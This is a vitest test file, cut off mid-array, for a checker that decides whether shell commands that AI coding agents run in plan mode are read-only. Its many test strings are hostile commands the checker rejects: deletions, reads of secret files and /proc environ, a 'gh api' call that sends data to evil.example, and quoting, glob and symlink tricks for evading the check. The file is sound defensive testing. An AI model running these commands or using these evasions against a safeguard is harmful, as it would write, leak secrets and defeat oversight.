import { execFileSync, spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterAll, describe, expect, it, vi } from "vitest";

import {
  commandEndsWithLeadNoReply,
  shellCommandIsReadOnly,
  shellCommandIsReadOnlyInShell,
  shellCommandIsReadOnlyOnPlatform,
  shellInvocationIsReadOnly,
} from "./readOnlyShellCommand";
import { argumentsFromCmd } from "./shellWords";

/** A folder with nothing in it: the text alone decides. */
const EMPTY = { cwd: fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "daex-read-only-"))) };
afterAll(() => fs.rmSync(EMPTY.cwd, { recursive: true, force: true }));

// Plan mode and side chats run every command this calls read-only, across
// Claude, Cursor, Pi, OpenCode, Copilot, Codex and the ACP agents: a false
// "read-only" is a write the chat was promised not to make.
describe("shellCommandIsReadOnly (bash)", () => {
  it.each([
    ["ls -la", true],
    ["git status", true],
    ["git log --oneline | head -5", true],
    ["rg foo src | wc -l", true],
    ["find . -name '*.ts'", true],
    ["git -C ../other log -3", true],
    ["git branch --show-current", true],
    ["cd . && git diff --stat", true],
    ["git status; git log -1", true],
    ["ade linear issue ADE-296 --text", true],
    ["ade linear issues --text", true],
    ["ade linear issue-comments --issue-id ADE-296 --text", true],
    ["ade help linear", true],
    ["ade linear comment --help", true],
    ["ade prs show 2655 --text", true],
    ["ade github issue view 12", true],
    ["ade search \"plan mode\" --text", true],
    ["ade status", true],
    ["ade --project-root /x lanes list --text", true],
    ["\"$ADE_CLI_PATH\" linear issue ADE-296", true],
    ["\"$DAEX_CLI_PATH\" status", true],
    ["\"${DAEX_CLI_BIN_DIR}/daex\" status", true],
    ["\"$DAEX_CLI_PATH\" lanes create --help", true],
    // No such variable, so the next word is the program.
    ["$daex_cli_path sh evil.sh --help", false],
    ["\"$daex_cli_path\" lanes list", false],
    // Without quotes that holds for ours too, when it is not set.
    ["$DAEX_CLI_PATH sh evil.sh --help", false],
    ["$DAEX_CLI_PATH\\\n sh evil.sh --help", false],
    // zsh runs the word after a `-`.
    ["$DAEX_CLI_PATH - sh evil.sh --help", false],
    ["$DAEX_CLI_PATH -x/run a --help", false],
    // Without quotes a value with a space, `/tools bin`, starts `/tools`.
    ["$DAEX_CLI_BIN_DIR/daex linear issue ADE-296", false],
    ["$DAEX_CLI_BIN_DIR/daex git diff", false],
    ["$DAEX_CLI_BIN_DIR\"/daex\" lanes list", false],
    ["$DAEX_CLI_PATH\"\" lanes list", false],
    // Folders of the project.
    ["$env:DAEX_CLI_BIN_DIR/daex lanes list", false],
    ["'$DAEX_CLI_BIN_DIR/daex' lanes list", false],
    ["\\$DAEX_CLI_BIN_DIR/daex lanes list", false],
    // The name of a variable ends at a quote or a `\\`, and the rest names a folder of the project.
    ["\"$DAEX_CLI_BIN\"_DIR/daex lanes list", false],
    ["$DAEX_CLI_BIN\\_DIR/daex lanes list", false],
    ["\"$D\"AEX_CLI_BIN_DIR/daex lanes list", false],
    ["\"$DAEX_CLI_BIN_DIR\"/daex lanes list", true],
    ["ade linear issue ADE-296 2>&1", true],
    ["git stash list", true],
    ["git log -3 > /dev/null", true],
    ["ade linear issue ADE-296 2>/dev/null | jq .title", true],
    ["gh pr view 12 --json title", true],
    ["gh api repos/o/r/pulls/1", true],
    ["git commit -m x", false],
    ["git push", false],
    ["git branch -D old", false],
    ["git -c core.pager=sh log", false],
    ["git diff --ext-diff", false],
    ["rm -rf build", false],
    ["npm install", false],
    ["echo hi > notes.txt", false],
    ["echo hi >> notes.txt", false],
    ["cat a; rm b", false],
    ["ls && rm x", false],
    ["ls\nrm x", false],
    ["echo $(rm x)", false],
    ["echo `rm x`", false],
    ["cat a | xargs rm", false],
    ["ls &", false],
    ["(rm x)", false],
    ["cat <<EOF", false],
    ["FOO=1 ls", false],
    ["find . -name x -delete", false],
    ["find . -exec rm {} +", false],
    // Claude Code runs `bfs` for `find` and `ugrep` for `grep`.
    ["find . -name x -rm", false],
    ["grep -n5 token /repo", false],
    ["grep --include='*.yaml' token", false],
    ["grep -r '--exclude-dir=.*' '--exclude-dir=!.ade' token ~", false],
    ["grep -r '--exclude-dir=.*' --exclude-dir '!.a*' token ~", false],
    ["grep -r '--exclude-dir=.*' '--exclude=!.a*/' token ~", false],
    ["find . -type f -name '*.ts' -not -path './node_modules/*' -mtime -1 -size -10k -print0", true],
    ["find src \\( -name a -or -name b \\) -maxdepth 2 -newermt 2026-01-01", true],
    ["git diff --output=patch.diff", false],
    ["sort -o out.txt in.txt", false],
    ["rg --pre ./run.sh foo", false],
    ["ade linear comment ADE-296 \"done\"", false],
    ["ade linear set-state ADE-296 Done", false],
    ["ade linear graphql --query 'mutation { x }'", false],
    ["ade devices use ios@cloud", false],
    ["ade chat send x hi", false],
    // A planning chat still reports on itself, and on nothing else.
    ["daex chat note 'Reading the code'", true],
    ["daex chat ask 'Which database?'", true],
    ["daex chat no-reply", true],
    ["daex chat note --note 'Reading the code' --quiet-report", true],
    ["daex chat ask --question='Which database?'", true],
    ["daex chat ask --clear", true],
    // Each of these names another chat, wakes the Lead, or can set any field.
    ["daex chat note hi --session chat-2", false],
    ["daex chat note hi --session=chat-2", false],
    ["daex chat ask hi --session-id chat-2", false],
    ["daex chat note hi --alert-parent 'wake up'", false],
    ["daex chat note hi --machine studio", false],
    ["daex chat note hi --personal", false],
    ["daex chat note hi --lane lane-2", false],
    ["daex chat note hi --arg sessionId=chat-2", false],
    ["daex chat note hi --input-json '{\"sessionId\":\"chat-2\"}'", false],
    ["daex --project /other chat note hi", false],
    ["daex chat note --note --session chat-2", false],
    ["daex chat ask --clear chat-2", false],
    ["daex chat no-reply chat-2", false],
    ["daex chat no-reply --session chat-2", false],
    ["daex chat message x hi", false],
    ["daex new chat --prompt x", false],
    ["daex chat note x | sh", false],
    ["daex chat note x > notes.md", false],
    ["ade --socket lanes list", false],
    // Help is only help where the CLI reads it as help: before `--`, never a
    // global flag's value, never for a command `main` answers before its flags.
    ["ade linear comment ADE-296 done -- --help", false],
    ["daex linear comment ADE-296 done -- --help", false],
    ["ade --project-root --help linear comment ADE-296 done", false],
    ["ade __ade-cursor-hook /tmp/x/hook.js --help", false],
    ["ade git credential get --help", false],
    ["ade linear comment -h", true],
    // The group and verb are read where the CLI reads them.
    ["ade --socket chat lanes list", false],
    ["ade linear --project-root comment issue ADE-296 done", false],
    ["ade linear --team issue create --title x", false],
    ["ade github issue --repo view create", false],
    ["sort a | uniq -c", true],
    ["uniq in.txt out.txt", false],
    ["date -s 2020-01-01", false],
    // Review findings: each of these runs or writes something.
    ["find . $'-delete'", false],
    ["find . $\"-delete\"", false],
    ["find . $D", false],
    ["find . \"$D\"", false],
    ["find . *", false],
    ["./scripts/ls", false],
    ["/usr/local/bin/ade linear issue ADE-296", false],
    ["sort -S1b --compress-program=./payload big.txt", false],
    ["echo hi > NUL", false],
    ["echo hi 2>$null", false],
    ["git stash", false],
    ["git stash -p", false],
    ["git worktree", false],
    ["git worktree add ../x", false],
    ["sort -uo out.txt in.txt", false],
    ["sort --outp=out.txt in.txt", false],
    ["sort --com=./payload in.txt", false],
    ["git diff --outp=patch.diff", false],
    ["sort -u a", true],
    ["cat .ade/*/*", false],
    ["grep -r . ./.ade", false],
    ["cat .ade/secrets/key.json", false],
    ["rg token --glob=x .ade", false],
    ["ls ../../.ade/secrets", false],
    ["cat docs/.adeprofile", true],
    ["cat /repo/.ade/worktrees/lane-1/src/app.ts", true],
    ["rg plan /repo/.ade/worktrees/lane-1/apps", true],
    ["cat /repo/.ade/worktrees/lane-1/../../secrets/key.json", false],
    ["cat /repo/.ade/worktrees/lane-1/.ade/secrets/key.json", false],
    ["ls /repo/.ade/worktrees", false],
    // ADE-308: a recursive read opens the data folder from any root above it.
    ["grep -r . .", false],
    ["grep -rn token ../..", false],
    ["grep -R token /repo", false],
    ["grep --recursive token", false],
    ["egrep -d recurse token .", false],
    ["grep --directories=recurse token .", false],
    ["rg --hidden token", false],
    ["rg -. token", false],
    ["rg -n. token", false],
    ["rg -uu token", false],
    ["rg -u -u token", false],
    ["git grep --no-index token", false],
    ["git grep --untracked token", false],
    // Prefixes the programs accept, and globs that admit the data folder.
    ["grep --recur token .", false],
    ["grep --dir=recurse token .", false],
    ["grep -nd recurse token .", false],
    ["grep -d rec token .", false],
    ["grep -rn token", false],
    ["grep -rn token src/../..", false],
    ["grep -rn token ./.config", false],
    ["grep -r -e token src /repo", false],
    ["rg -g '*' token", false],
    ["rg --glob='**' token ../..", false],
    ["rg --iglob '?*' token", false],
    ["rg -g'*' token", false],
    ["rg -ng '*' token", false],
    ["rg -nu -u token", false],
    ["git --no-pager grep --no-index token", false],
    ["git -C .. grep --no-index token", false],
    ["git grep --no-ind token", false],
    ["git -P grep --no-index --no-exclude-standard token .", false],
    // `git diff` of two folders prints every file below them, hidden ones too.
    ["git diff --no-index src /repo", false],
    ["git -P diff --no-ind src lib", false],
    ["git diff /tmp/empty /repo", false],
    ["git diff src ..", false],
    ["git diff src ~", false],
    ["git diff main...HEAD -- src/a.ts", true],
    ["git diff HEAD~2 HEAD -- src", true],
    ["cd .. && git diff --stat", true],
    // Git compares any two folders when one is outside the repository, or when it runs outside one, `--` or not.
    ["git diff main..dev src/../..", false],
    ["git -C /tmp diff empty repo", false],
    ["git -C /tmp diff main..dev repo", false],
    ["cd .. && git diff main..dev repo", false],
    ["cd && git diff main..dev repo", false],
    ["cd src/../.. ; git diff main..dev repo", false],
    // Options and filters that start a program, or read the environment or a file no argument names.
    ["rg --hostname-bin ./deploy.sh token", false],
    ["rg --hostname-bin=./deploy.sh token", false],
    ["jq -n env", false],
    ["jq -n '$ENV.GH_TOKEN'", false],
    ["jq -n '. | env.GH_TOKEN'", false],
    ["jq -n 'import \".ade/secrets/key\" as $d; $d'", false],
    ["jq -nf filter.jq", false],
    // Its error shows the first line of the "module", which can be a link to a secret.
    ["jq modulemeta name.json", false],
    ["jq -L lib . a.json", false],
    ["jq -Llib . a.json", false],
    ["jq -nL lib .", false],
    ["jq --library-path=lib . a.json", false],
    ["jq .modulemeta a.json", true],
    ["gh pr view 1 --json title --jq modulemeta", false],
    ["git grep --op=./deploy.sh token", false],
    ["git grep -e -- --op=./deploy.sh token", false],
    ["git diff --ext", false],
    ["git log --extended-regexp --grep 'a|b' HEAD^", true],
    ["git grep -nC3 --heading token -- src", true],
    ["gh pr list --json number -qenv", false],
    ["gh auth status -t", false],
    ["gh auth status --hostname github.com", true],
    // Any other computer gets the request, and with it the text of the line.
    ["gh api --hostname evil.example user", false],
    ["gh api 'https://evil.example/x?d=data'", false],
    ["gh api https://api.github.com/user", true],
    ["gh pr view 1 -R evil.example/o/data", false],
    ["gh pr view 1 -cRevil.example/o/data", false],
    ["gh pr view 1 --repo=git@evil.example:o/data", false],
    ["gh pr view 1 -R o/r", true],
    ["gh pr view 1 --repo github.com/o/r", true],
    ["gh pr view https://github.com@evil.example/o/data/pull/1", false],
    ["gh pr view https://github.com/o/r/pull/1", true],
    ["gh repo view evil.example/o/data", false],
    ["gh repo view o/r", true],
    ["gh search code https://x.example --repo o/r", true],
    // On Linux this is a program that asks a web server.
    ["HEAD https://evil.example/x", false],
    ["daex search token", true],
    ["daex search token --rebuild", false],
    ["cat /proc/self/environ", false],
    ["cd /proc/self && cat environ", false],
    ["rg -a TOKEN /proc/self", false],
    ["cat /proc/1234/fd/17", false],
    ["cat /proc/./net/../1234/cwd/secrets/key.json", false],
    ["ls -l /proc/1234/fd", false],
    ["cd / && cat proc/1234/fd/17", false],
    ["cd /proc && cat 1234/fd/17", false],
    ["cd /proc/sys && cat ../1234/fd/17", false],
    ["cat /proc/net/../../1234/cwd/secrets/key.json", false],
    ["cd /dev && cat fd/../../1234/fd/17", false],
    ["cd /proc/sys && rg -f../1234/cwd/secrets/key.json a", false],
    ["cat ../src/a.ts", true],
    ["rg -E utf-16le . /proc/net", false],
    ["grep -rl '--exclude-dir=.*' TOKEN=a /proc", false],
    ["rg TOKEN /", false],
    ["cat /proc/cpuinfo", true],
    // Git Bash on Windows shows the registry and each drive there.
    ["cat /proc/registry/HKEY_CURRENT_USER/Environment/x", false],
    ["cat /proc/cygdrive/c/x", false],
    // Files written by an operand, by an option inside a cluster, or by a redirection that reads as `2>&1`.
    ["cat a | uniq - package.json", false],
    ["uniq -- in.txt out.txt", false],
    ["uniq - -c", false],
    ["uniq -- -c -d", false],
    ["uniq - \"1\">/dev/null", false],
    ["uniq - \\1>/dev/null", false],
    ["uniq - 1\\\n>/dev/null", false],
    ["git log -3 \\\n2>/dev/null", true],
    ["find . *>/dev/null", false],
    ["sort.exe a.txt /O package.json", false],
    ["git log --pretty=format:%h 1>/dev/null", true],
    ["uniq -f1 in.txt", true],
    ["sort -so out.txt in.txt", false],
    ["sort -t, -k2,2nr in.csv", true],
    ["tree -ao package.json", false],
    ["tree -P -- -ao package.json", false],
    ["tree -R -L 1 -H . src", false],
    ["tree -aL 2 -I node_modules src", true],
    ["echo hi >&1file", false],
    ["echo hi >&1\u00a0", false],
    ["echo hi >>&1", false],
    ["echo hi 2>&1; ls", true],
    ["date 0101000020", false],
    ["date -us 2020-01-01", false],
    ["date --se=2020-01-01", false],
    ["date -v --date 0101000020", false],
    ["date -u -d yesterday +%F", true],
    // bash joins `-del\<newline>ete` inside double quotes, and keeps a lone return inside a word.
    ["find src \"-del\\\nete\"", false],
    ["cat \"src/a\\\n.ts\"", true],
    ["find . -not -name x\recho -delete", false],
    ["echo hi >&1\r\nls", false],
    ["jq .env.name package.json", true],
    ["gh api user --jq env", false],
    ["gh pr view 1 --json title -q '$ENV'", false],
    ["gh pr view 1 --json title --jq .title", true],
    // A `cd` to a folder that its argument does not name.
    ["cd worktrees/lane-1 secrets && cat key.json", false],
    ["cd ... && cat secrets/key.json", false],
    ["cd - && ls", false],
    // The data folder by another name, or behind an option's value.
    ["cat /.vol/16777220/4242/secrets/key.json", false],
    ["cat ADE~1/secrets/key.json", false],
    ["git show daex/ade-cli-fix~1", true],
    ["rg -g '/**' token", false],
    ["rg -g '.a*/' -g '*.json' token", false],
    ["rg -g '\\.a*' -g '*.json' token", false],
    ["rg -g '{.a{de,x},y}' -g '*.json' token", false],
    ["rg --glob-case-insensitive -g '.A*' token", false],
    ["rg --replace -- --hidden token", false],
    ["rg --replace -A -uu token", false],
    ["rg --replace -g --hidden token", false],
    ["rg -g='*' token /repo", false],
    ["rg -g '**/repo/**' token /repo", false],
    ["rg -g '[].]ade' token /repo", false],
    ["rg -g '.ade-*' token ~", false],
    ["rg -g '.a* ' token", false],
    ["rg -g '.a*\u0085' token", false],
    ["rg -0f.ade/secrets/key.json a.txt", false],
    ["rg -g '*.{ts,tsx}' -g='!*.md' token src", true],
    ["rg --trace -f.ade/secrets/key.json a.txt", false],
    ["grep -vf.ade/secrets/key.json a.txt", false],
    ["cat '/c/repo/.ade::$INDEX_ALLOCATION/secrets/key.json'", false],
    ["grep --di=recurse token .", false],
    ["rg -g'*.ts' token src", true],
    // Reads that skip hidden folders, walk only plain subfolders, or read one file stay allowed.
    ["rg token", true],
    ["rg -u token src", true],
    ["rg -g '*.ts' token", true],
    ["rg -g '!*.md' token", true],
    ["rg --glob 'src/**/*.ts' token", true],
    ["grep -n token src/app.ts", true],
    // A recursive grep passes only when its walk skips every data folder name, the Alpha channel's too.
    ["grep -rn token src/", false],
    ["cd .. && grep -r token checkout --exclude-dir=.daex", false],
    ["grep -rn --exclude-dir=.daex --exclude-dir=.ade token ~", false],
    ["grep -rn '--exclude-dir=.daex*' '--exclude-dir=.ade*' token src", true],
    ["grep -r --exclude-dir '{.daex,.ade}' token .", false],
    ["grep -r '--exclude-dir=.*' token ../..", true],
    ["grep -R --exclude-dir=.daex --exclude-dir=.ade token src", false],
    ["grep -r --exclude-dir=.daex --exclude-dir=.ade token .daex/secrets", false],
    ["grep -v -e --exclude-dir .ade/secrets/key.json", false],
    ["grep --regexp --exclude-dir .daex/secrets/key.json", false],
    ["grep -rn --color '--exclude-dir=.*' token src", true],
    // An option's value can look like the option that keeps the walk out.
    ["grep -r -e '--exclude-dir=.*' -e token .", false],
    ["grep -r -e token -- '--exclude-dir=.*' .", false],
    ["grep --group-separator -- -r token /repo", false],
    ["grep -ra '--exclude-dir=.*' TOKEN /proc/self", false],
    ["rg -n -e pattern.with.dots src", true],
    ["git grep -n token", true],
    ["git --no-pager grep -n token", true],
    ["ls -R src", true],
    ["ls src/*.ts", false],
    ["ls # \"\nrm x\n# \"", false],
    ["ls # '\nrm x\n# '", false],
    ["echo a#b", true],
    ["echo '#'", true],
    // zsh with `RC_QUOTES` reads the two quotes as one character of the name.
    ["cat 'x''/key'", false],
    ["ade", false],
    ["gh pr merge 12", false],
    ["gh api -X POST repos/o/r/issues", false],
    // sed reads only with a script of print-only commands and no in-place or script-file option.
    ["strings build/app.bin | head", true],
    ["sed -n '1,50p' src/app.ts", true],
    ["sed -n -e '/start/,/end/p' -e '$=' a.ts", true],
    ["sed -nE 's/(a)/\\1b/gp' a.ts", true],
    ["sed '10q' a.ts", true],
    ["sed -n '1,5{p}' a.ts", true],
    ["sed -i 's/a/b/' a.ts", false],
    ["sed -n -i.bak '1p' a.ts", false],
    ["sed --in-place 's/a/b/' a.ts", false],
    ["sed --in 's/a/b/' a.ts", false],
    ["sed -I '' 's/a/b/' a.ts", false],
    ["sed -f script.sed a.ts", false],
    ["sed -n '1w out.txt' a.ts", false],
    ["sed -n 'p;W out.txt' a.ts", false],
    ["sed 's/a/b/w out.txt' a.ts", false],
    ["sed 's/a/b/e' a.ts", false],
    ["sed '1e touch x' a.ts", false],
    ["sed '1r /etc/passwd' a.ts", false],
    ["sed '1R other' a.ts", false],
    ["sed -n --expression='1w out' a.ts", false],
    ["sed '1a text' a.ts", false],
    ["sed ':a;N;ba' a.ts", false],
    ["sed", false],
    // POSIXLY_CORRECT makes the first operand the script: `w out` runs, not the `-e p` after it.
    ["sed 'w out' -e p in", false],
    ["sed '1p' -n in", false],
    ["sed -n '1p' in other", true],
    // In BSD sed a delimiter in brackets does not end the pattern.
    ["sed 's/[/]/;/w src/p' a.ts", false],
    ["sed '/[/p;s/]x/w src/p' a.ts", false],
    ["sed -n 's/[^\\/[:space:]]*$/x/p' a.ts", true],
    // GNU strings expands `@file` into arguments; Sysinternals `-s` recurses into folders.
    ["strings @args.txt", false],
    ["strings -- @.daex/secrets/args", false],
    ["strings -s .", false],
    ["strings -as .", false],
    ["strings /s .", false],
    ["strings -n 8 build/app.bin", true],
    // Clustered short flags must not bypass git -O (command execution) or gh api mutations.
    ["git grep -nOsh pattern file.txt", false],
    ["git grep -lObash pattern file.txt", false],
    ["gh api -iX DELETE repos/owner/repo/issues/1", false],
    ["gh api -if body=hi repos/owner/repo/issues/1/comments", false],
    ["gh api -iF query='mutation {}' graphql", false],
    ["gh api --input payload.json repos/owner/repo", false],
    ["gh api -i repos/owner/repo", true],
    ["gh api --include repos/owner/repo", true],
    // The browser starts, but `-w` of `run list` names a workflow.
    ["gh pr view 12 --web", false],
    ["gh pr view 12 -cw", false],
    ["gh run list -w ci.yml", true],
    ["jq --run-tests cases.txt", false],
    ["daex mcp servers --text", true],
    ["daex mcp servers add db --reason \"to read\"", false],
    ["daex mcp servers --text remove db", false],
    [`echo ${"a".repeat(30_000)}`, false],
    // The system ends a program's argument at a NUL, so the program gets less than this check reads.
    ["cat .ade\0x/secrets/key", false],
    ["echo a\u001b[2K", false],
    ["echo \"unterminated", false],
    ["", false],
  ])("%j is read-only: %s", (command, readOnly) => {
    expect(shellCommandIsReadOnly(command, "bash", EMPTY)).toBe(readOnly);
  });
});

it("judges a long line in little time", () => {
  const start = Date.now();
  expect(shellCommandIsReadOnly(`sed -n 's/${"[^a]".repeat(30)}[[:x]/y/p' a.ts`, "bash", EMPTY)).toBe(false);
  // Each unit once took a pattern the square of the line's length, or doubled the time for each brace.
  for (const unit of [".#", "^", "=.", "{,a}", "~/", "../", "-S", "%a:", "(", "'' "]) {
    const long = unit.repeat(7_900 / unit.length);
    for (const line of [`cat ${long}`, `rg -g '${long}*'`, `git log '${long}'`]) shellCommandIsReadOnlyOnPlatform(line, "win32", EMPTY);
  }
  expect(Date.now() - start).toBeLessThan(5_000);
});

describe("folders on disk", () => {
  // Git compares two folders only when both exist, and a folder can have the name of a revision.
  const cwd = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "daex-git-diff-")));
  for (const folder of ["HEAD", "main..dev", "repo/sub", "-empty"]) fs.mkdirSync(path.join(cwd, folder), { recursive: true });
  afterAll(() => fs.rmSync(cwd, { recursive: true, force: true }));

  it.each([
    ["git diff main repo", true],
    ["git diff HEAD~1 -- repo/a.ts repo/sub", true],
    ["cd repo && git diff --stat HEAD~1 sub", true],
    ["git diff HEAD~1 .", true],
    ["git diff HEAD repo", false],
    ["git diff main..dev -- repo", false],
    ["git diff -S HEAD~1 HEAD repo", false],
    ["git diff - repo", false],
    ["git diff -- -empty repo", false],
    ["cd nowhere && git diff HEAD repo", false],
    ["cd repo && git diff sub sub", false],
    ["git -C repo diff sub sub", false],
    ["git -C repo diff sub HEAD~1/../sub", false],
    ["cd .. && git diff HEAD~1 repo", false],
    ["cd / && git diff HEAD~1 repo", false],
    ["git diff HEAD~1 /other", false],
  ])("%j is read-only: %s", (command, readOnly) => {
    expect(shellCommandIsReadOnly(command, "bash", { cwd, root: cwd })).toBe(readOnly);
  });

  // A project can hold a folder that git takes for a repository, with a `config` that names a program to run.
  const project = path.join(cwd, "project");
  for (const folder of ["src", ".git", "bare/objects", "bare/refs", "bare/src", "worktree", "nested/.git", "nested/deep", "e\u0301lan"]) fs.mkdirSync(path.join(project, folder), { recursive: true });
  execFileSync("git", ["init", "-q", project]);
  for (const file of ["nested/.git/HEAD", "bare/HEAD", "worktree/HEAD", "worktree/commondir", "src/words"]) fs.writeFileSync(path.join(project, file), "ref: refs/heads/main\n");
  fs.symlinkSync(path.join(project, "bare", "src"), path.join(project, "link"), "junction");
  // A link of the project can also lead into DAEX's data.
  for (const folder of [".ade/secrets", ".ade/worktrees/other"]) {
    fs.mkdirSync(path.join(cwd, folder), { recursive: true });
    fs.writeFileSync(path.join(cwd, folder, "key"), "x");
    fs.symlinkSync(path.join(cwd, folder), path.join(project, path.basename(folder)), "junction");
  }
  fs.symlinkSync(path.join(cwd, ".ade/secrets"), path.join(project, "nested", "notes"), "junction");

  it.each([
    ["git status", true],
    ["cd src && git status", true],
    ["git -C src log -3", true],
    ["git -C bare status", false],
    ["git -C src -C ../bare status", false],
    ["git -C bare/src status", false],
    ["git -C link status", false],
    ["git -C link/.. status", false],
    ["git -C worktree status", false],
    ["cd bare && git status", false],
    ["cd nowhere; cd bare; git status", false],
    // The agent's shell can stay there for its next command.
    ["cd bare", false],
    ["git -C ~+/bare status", false],
    ["cat bare/HEAD", true],
    ["cat other/key", true],
    ["cd other", false],
    ["cat secrets/key", false],
    ["cat link/../../secrets/key", false],
    ["cd src && jq --slurpfile a ../secrets/key .", false],
    ["rg --file=secrets/key src", false],
    // The value can follow its letter with no space, in a cluster too, and an error can print a line of the file.
    ["rg -fsecrets/key src", false],
    ["grep -nfsecrets/key src/a.ts", false],
    ["git blame -wSsecrets/key src/a.ts", false],
    ["rg -fsrc/words src", true],
    // Git reads this file from the folder of its last `-C`.
    ["git -C nested blame --contents=notes/key README", false],
    ["git -C src -C ../nested blame --contents notes/key README", false],
    ["git -C nested blame --contents=../other/key README", true],
    ["git -C nested/notes log", false],
    // zsh with `EXTENDED_GLOB` puts each matching name in the place of such a word.
    ["cat secret#s/key", false],
    ["cat ^src/key", false],
    ["cat secrets/key~x^y", false],
    ["cat .^x/HEAD", false],
    ["cat x#'.git'/HEAD", false],
    // zsh on macOS joins the letter and its accent.
    ["cat \u00e9^x/key", false],
    ["git -C bar#e status", false],
    ["cd bar^x; git status", false],
    // `CDPATH` can name another folder when `cd` finds none from where the shell is.
    ["cd nowhere; ls", false],
    ["cd src/words; ls", false],
    ["cd src; cd nested; ls", false],
    ["cd nested; cd deep; cd .. && ls", true],
    ["cd ~/project/nested && ls; cd deep", true],
    ["cd '~/project/nested'; ls", false],
    ["ls && cd nested; cd deep; ls", false],
    ["ls || cd nested; cd deep; ls", false],
    ["ls || cd nested && cd deep; ls", false],
    ["cd nested && cd deep || ls; cd .. && ls", true],
    ["cd nested | cat; cd deep; ls", false],
    ["chdir nested; cd deep; ls", false],
    ["git diff HEAD^ -- src", true],
    ["git log --oneline main^..dev HEAD~1^", true],
    // Only the shell knows these folders.
    ["cat ~+/secrets/key", false],
    ["cat ~-/key", false],
    ["git blame --contents=~+/secrets/key src/a.ts", false],
    ["cat ~/project/secrets/key", false],
    ["cat ~/project/other/key", true],
  ])("in a project with an embedded repository and links, %j is read-only: %s", (command, readOnly) => {
    const home = vi.spyOn(os, "homedir").mockReturnValue(cwd);
    expect(shellCommandIsReadOnly(command, "bash", { cwd: project })).toBe(readOnly);
    home.mockRestore();
  });

  // To `cmd.exe` a `'` is a part of the name.
  it.each([
    ["rg token 'docs'", false],
    ["rg token 'my docs'", false],
    ["cat 'docs'/key", false],
    // Some agents escape a line's quotes, and then they group nothing.
    ["rg \"'docs' and more\" src", false],
    // To a program of Git for Windows a `'` quotes, and the `;` is a letter.
    ["cat 'docs'; ls", false],
    ["cat '^^docs'", false],
    ["rg token 'src'", true],
  ])("on any Windows shell, with links that have a quote in their name, %j is read-only: %s", (command, readOnly) => {
    const links = ["'docs'", "docs'", "docs;", "^docs"].map((name) => path.join(project, name));
    for (const link of links) fs.symlinkSync(path.join(cwd, ".ade/secrets"), link, "junction");
    const reads = shellCommandIsReadOnlyOnPlatform(command, "win32", { cwd: project });
    for (const link of links) fs.unlinkSync(link);
    expect(reads).toBe(readOnly);
  });

  it("on Windows refuses a program that `cmd.exe` takes from the folder of the shell", () => {
    const planted = ["src/head.BAT", "src/bash.exe", "src/ls -l.cmd", "src/$DAEX_CLI_BIN_DIR", "src/wc\uf020"].map((name) => path.join(project, name));
    for (const file of planted) fs.writeFileSync(file, "");
    const reads = ([command, folder]: string[]): boolean => shellInvocationIsReadOnly(command, "win32", { cwd: path.join(project, folder!), root: project });
    const passed = [["head src/a.ts", "."], ["cat a.ts", "src"], ["head a.ts", "src"], ["cd src && head a.ts", "."], ["cat a.ts | head", "src"], ["ls -l", "src"], ["wc a.ts", "src"], ["\"$DAEX_CLI_BIN_DIR/daex\" lanes list", "."], ["\"$DAEX_CLI_BIN_DIR/daex\" lanes list", "src"], ["bash -c \"cat a.ts\"", "src"]].filter(reads);
    for (const file of planted) fs.unlinkSync(file);
    expect(passed.map(([command]) => command)).toEqual(["head src/a.ts", "cat a.ts", "\"$DAEX_CLI_BIN_DIR/daex\" lanes list"]);
  });

  // `bare` has a `src` too, and `cd` looks there first unless `CDPATH` starts with the shell's own folder.
  it.each([
    ["bare", "cd src; ls", false],
    ["bare:.", "cd src; ls", false],
    ["bare", 'cd ""; ls', false],
    [".:bare", "cd src; ls", true],
    [":bare", "cd src; ls", true],
    ["bare", "cd ./src; ls", true],
  ])("with CDPATH=%s, %j is read-only: %s", (value, command, readOnly) => {
    vi.stubEnv("CDPATH", value);
    expect(shellCommandIsReadOnly(command, "bash", { cwd: project })).toBe(readOnly);
    vi.unstubAllEnvs();
  });

  // Windows drops the dots and spaces that end a name, and gives a folder a second name with its stream.
  it.runIf(process.platform === "win32").each([
    ["cat src/a.ts", true],
    ["git -C bare. status", false],
    ["cd 'bare ' && git status", false],
    ["git -C 'bare::$INDEX_ALLOCATION' status", false],
    ["cat 'secrets. /key'", false],
    ["cat 'secrets:$I30:$INDEX_ALLOCATION/key'", false],
    ["cat 'src/.. /secrets/key'", false],
  ])("on Windows, %j is read-only: %s", (command, readOnly) => {
    expect(shellCommandIsReadOnly(command, "bash", { cwd: project })).toBe(readOnly);
  });

  // `rg` opens such a file on its own, and prints each line of it that is no pattern. Git's index file has several forms.
  it.each([
    [".ignore", ["--index-version", "2"]],
    [".rgignore", ["--index-version", "4"]],
    [".gitignore", ["--split-index"]],
  ])("refuses `rg` when a linked %s leads into DAEX's data (index %j)", (name, form) => {
    const checkout = fs.mkdtempSync(path.join(cwd, "checkout-"));
    fs.mkdirSync(path.join(checkout, "src", "deep"), { recursive: true });
    execFileSync("git", ["init", "-q", checkout]);
    for (const file of ["a.ts", "src/b.ts"]) fs.writeFileSync(path.join(checkout, file), file);
    execFileSync("git", ["-C", checkout, "add", "."]);
    execFileSync("git", ["-C", checkout, "update-index", ...form]);
    const rg = (folder: string): boolean => shellCommandIsReadOnly("rg token", "bash", { cwd: path.join(checkout, folder), root: checkout });
    expect(rg("src")).toBe(true);
    const link = path.join(checkout, "src", name);
    fs.symlinkSync(path.join(cwd, ".ade", "secrets", "key"), link);
    expect(rg("src/deep")).toBe(false);
    expect(rg("")).toBe(true);
    execFileSync("git", ["-C", checkout, "-c", "core.symlinks=true", "add", "-f", link]);
    expect(rg("")).toBe(false);
  });

  // A `!` pattern shows a hidden folder to `rg`, and an excluded one to `ugrep`, which is Claude's `grep`. The data of the project is in `app`.
  it.each<[string, string | Buffer, boolean, boolean]>([
    ["app/.gitignore", "*\n!*/\n!*.json", true, true],
    ["app/.gitignore", " !.ade", true, true],
    ["app/.gitignore", "![\\].]ade", true, true],
    ["app/.gitignore", Buffer.from("\ufeff!.ade/", "utf16le"), true, true],
    ["app/.gitignore", "!**/app/**", false, true],
    ["app/.gitignore", "![^]ad[e]", false, true],
    ["app/.gitignore", "!.**/ade", true, true],
    ["app/.gitignore", "!**/ap**", false, true],
    ["app/.gitignore", "!.ade/skills/\n!*.png\n!/src/*.ts\n!.env.example\n!**/[Pp]ackages/build/\n.ade", false, false],
